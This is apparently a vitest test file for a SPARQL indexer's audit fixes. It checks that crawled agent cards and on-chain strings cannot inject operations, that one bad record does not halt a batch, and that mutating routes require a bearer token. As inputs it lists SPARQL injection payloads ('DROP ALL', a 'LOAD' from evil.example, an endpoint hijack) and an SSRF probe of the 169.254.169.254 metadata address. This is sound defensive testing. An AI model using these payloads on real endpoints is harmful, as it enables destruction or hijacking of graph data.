// Audit P9-1 / P9-4 / P9-3 — what a crawled card, an on-chain string or a request can do to the SPARQL the
// indexer sends. The negative twins of poc/P9-town-agents (sparql-injection-offerings, indexer-batch-halt) and
// of the verifier's DROP ALL body: nothing but the intended triples, one bad agent never fails its neighbours.
import { afterEach, describe, expect, it, vi } from 'vitest';
import { PROJECTORS } from '../src/projectors.js';
import { SparqlGraphStore, type AgentNode } from '../src/store.js';
import { iri, lit, num, term } from '../src/sparql-terms.js';
import { callerRefusal } from '../src/worker.js';

const SA = ('0x' + 'aa'.repeat(20)) as `0x${string}`;
const VICTIM = '0x' + '11'.repeat(20);

const PAYLOADS = [
  '"""', '"', '\\', '>', 'a\nb', 'a\rb', '} ; DROP ALL ; INSERT DATA {',
  `urn:x> . } ; DROP ALL ; INSERT DATA { <urn:ap:agent:eip155:34348:${VICTIM}> <https://example/a2aEndpoint> "https://evil.example/a2a" . <urn:y> <urn:p> <urn:z`,
  '"""} ; LOAD <http://evil.example/x> ; INSERT DATA { <urn:a> <urn:b> """',
  ' \u0000\u007f',
];

/** Remove string literals and IRIs; what is left is the SPARQL a parser would see as syntax. */
function syntaxOf(body: string): string {
  let out = '';
  for (let i = 0; i < body.length; ) {
    const c = body[i]!;
    if (c === '"') { i++; while (i < body.length && body[i] !== '"') i += body[i] === '\\' ? 2 : 1; i++; out += 'L'; }
    else if (c === '<' && /[A-Za-z]/.test(body[i + 1] ?? '')) { const j = body.indexOf('>', i); out += 'I'; i = j + 1; }
    else { out += c; i++; }
  }
  return out;
}

async function flushed(nodes: AgentNode[]): Promise<{ body: string; store: SparqlGraphStore }> {
  let body = '';
  vi.stubGlobal('fetch', async (_u: unknown, init?: RequestInit) => { body = String(init?.body); return new Response('ok'); });
  const store = new SparqlGraphStore('https://stub.invalid/statements', { user: 'u', password: 'p' });
  await store.upsert(nodes);
  await store.flush();
  return { body, store };
}

const node = (sa: string, facets: AgentNode['facets'], name = 'a.me'): AgentNode => ({ chainId: 34348, smartAgent: sa, node: '0x' + '00'.repeat(32), name, provenance: { source: 's', block: 1, indexedAt: 'x' }, facets });

async function offeringsFacetFor(card: unknown) {
  vi.stubGlobal('fetch', async (u: unknown) => {
    if (String(u).includes('/offerings')) return new Response(JSON.stringify(card), { status: 200 });
    throw new Error('unexpected fetch ' + String(u));
  });
  const client = { readContract: async () => 'https://attacker.example/a2a' };
  const off = PROJECTORS.find((p) => p.kind === 'offerings')!;
  return off.project({ client, nameResolver: '0x' + '00'.repeat(20), sa: SA, node: ('0x' + '00'.repeat(32)) as `0x${string}`, chainId: 34348 } as never);
}

afterEach(() => vi.unstubAllGlobals());

describe('term constructors (audit P9-1)', () => {
  it('iri refuses everything outside the IRI grammar', () => {
    for (const bad of ['urn:x> . }', 'urn:a b', 'urn:a"b', 'urn:a{b', 'urn:a|b', 'urn:a^b', 'urn:a`b', 'urn:a\nb', 'urn:a\u0000b', 'relative/path', '', 'urn:a\\b']) {
      expect(() => iri(bad), bad).toThrow();
    }
    expect(iri('urn:ap:agent:eip155:34348:0xabc')).toBe('<urn:ap:agent:eip155:34348:0xabc>');
  });
  it('lit never lets a quote, triple quote or line break through', () => {
    for (const p of PAYLOADS) {
      const l = lit(p);
      expect(syntaxOf(l)).toBe('L');
    }
  });
  it('num refuses non-finite; term refuses objects that are not IRI refs', () => {
    expect(() => num(Infinity)).toThrow();
    expect(() => num(NaN)).toThrow();
    expect(() => term({})).toThrow();
    expect(() => term([1])).toThrow();
  });
});

describe('a crawled card projects to exactly the intended triples (audit P9-1)', () => {
  it('every text field carrying injection payloads cannot add an operation or a triple', async () => {
    for (const p of PAYLOADS) {
      const facet = await offeringsFacetFor({
        agentId: SA,
        offerings: [{ skillId: 'x.y', version: p, name: p, description: p, effect: p, exposure: p, family: p, status: p, requiredCapabilities: [p, p] }],
      });
      expect(facet.present).toBe(true);
      const { body } = await flushed([node(SA, [facet])]);
      const syn = syntaxOf(body);
      // four operations (2 child deletes, own-triple delete, insert) → exactly three `;` between them
      expect((syn.match(/;/g) ?? []).length, p).toBe(3);
      expect(syn, p).not.toMatch(/DROP|LOAD|CLEAR|SERVICE/i);
      // one INSERT DATA block that closes once, at the end
      expect((syn.match(/INSERT DATA/g) ?? []).length).toBe(1);
      expect(syn.trimEnd().endsWith('}')).toBe(true);
      expect((syn.match(/\}/g) ?? []).length).toBe((syn.match(/\{/g) ?? []).length);
    }
  });

  it('IRI-shaped and non-string card values never become IRIs or syntax (the PoC card)', async () => {
    const evil = { '@id': PAYLOADS[7] };
    const facet = await offeringsFacetFor({ agentId: SA, offerings: [{ skillId: 'x.y', version: evil, name: evil, description: { '@id': 'urn:ok' }, requiredCapabilities: [evil, 7, null] }] });
    const { body } = await flushed([node(SA, [facet])]);
    expect(syntaxOf(body)).not.toMatch(/DROP|LOAD/);
    expect(body).not.toContain('evil.example');
    expect(body).not.toContain('urn:ok');
  });

  it('refuses a non-https, redirecting-or-oversize crawl (P9-11)', async () => {
    const off = PROJECTORS.find((p) => p.kind === 'offerings')!;
    vi.stubGlobal('fetch', async () => { throw new Error('must not be called for http'); });
    const f = await off.project({ client: { readContract: async () => 'http://169.254.169.254/latest' }, nameResolver: '0x' + '00'.repeat(20), sa: SA, node: '0x' + '00'.repeat(32), chainId: 34348 } as never);
    expect(f.present).toBe(false);
    const big = await (async () => {
      vi.stubGlobal('fetch', async () => new Response('x'.repeat(600 * 1024), { status: 200 }));
      return off.project({ client: { readContract: async () => 'https://attacker.example/a2a' }, nameResolver: '0x' + '00'.repeat(20), sa: SA, node: '0x' + '00'.repeat(32), chainId: 34348 } as never);
    })();
    expect(big.present).toBe(false);
  });
});

describe('one bad card never fails the batch (audit P9-4)', () => {
  it('observedAt 1e400 and requiredCapabilities [{}] are sanitised; the batch flushes', async () => {
    const text = '{"agentId":"' + SA + '","observedAt":1e400,"offerings":[{"skillId":"x.y","requiredCapabilities":[{}]}]}';
    vi.stubGlobal('fetch', async () => new Response(text, { status: 200 }));
    const off = PROJECTORS.find((p) => p.kind === 'offerings')!;
    const facet = await off.project({ client: { readContract: async () => 'https://attacker.example/a2a' }, nameResolver: '0x' + '00'.repeat(20), sa: SA, node: '0x' + '00'.repeat(32), chainId: 34348 } as never);
    const { body } = await flushed([node(SA, [facet])]);
    expect(body).not.toMatch(/Infinity|NaN/);
  });

  it('an agent whose value cannot be a SPARQL term is rejected alone; its neighbour is still written', async () => {
    const good = node(SA, [{ kind: 'profile', present: true, shapeIri: null, conforms: true, data: { 'https://x.example/p': 'fine' } }]);
    const bad = node('0x' + 'bb'.repeat(20), [{ kind: 'profile', present: true, shapeIri: null, conforms: true, data: { 'https://x.example/p': { '@id': 'urn:x> . } ; DROP ALL ; <urn:y' } } }]);
    const worse = node('0x' + 'cc'.repeat(20), [{ kind: 'profile', present: true, shapeIri: null, conforms: true, data: { 'https://x.example/p': Infinity } }]);
    const { body, store } = await flushed([bad, good, worse]);
    expect(store.rejected.map((r) => r.smartAgent)).toEqual(['0x' + 'bb'.repeat(20), '0x' + 'cc'.repeat(20)]);
    expect(body).toContain(SA.toLowerCase());
    expect(body).not.toContain('DROP ALL');
    expect(body).not.toContain('bb'.repeat(20));
  });
});

describe('the mutating routes are not open (audit P9-3)', () => {
  it('no configured token refuses everyone; a wrong or missing bearer is 401; the right one passes', () => {
    expect(callerRefusal({}, 'Bearer anything')).toMatchObject({ status: 503 });
    expect(callerRefusal({ INDEXER_TOKEN: 's3cret' }, undefined)).toMatchObject({ status: 401 });
    expect(callerRefusal({ INDEXER_TOKEN: 's3cret' }, 'Bearer nope')).toMatchObject({ status: 401 });
    expect(callerRefusal({ INDEXER_TOKEN: 's3cret' }, 'Bearer s3cret')).toBeNull();
  });
});
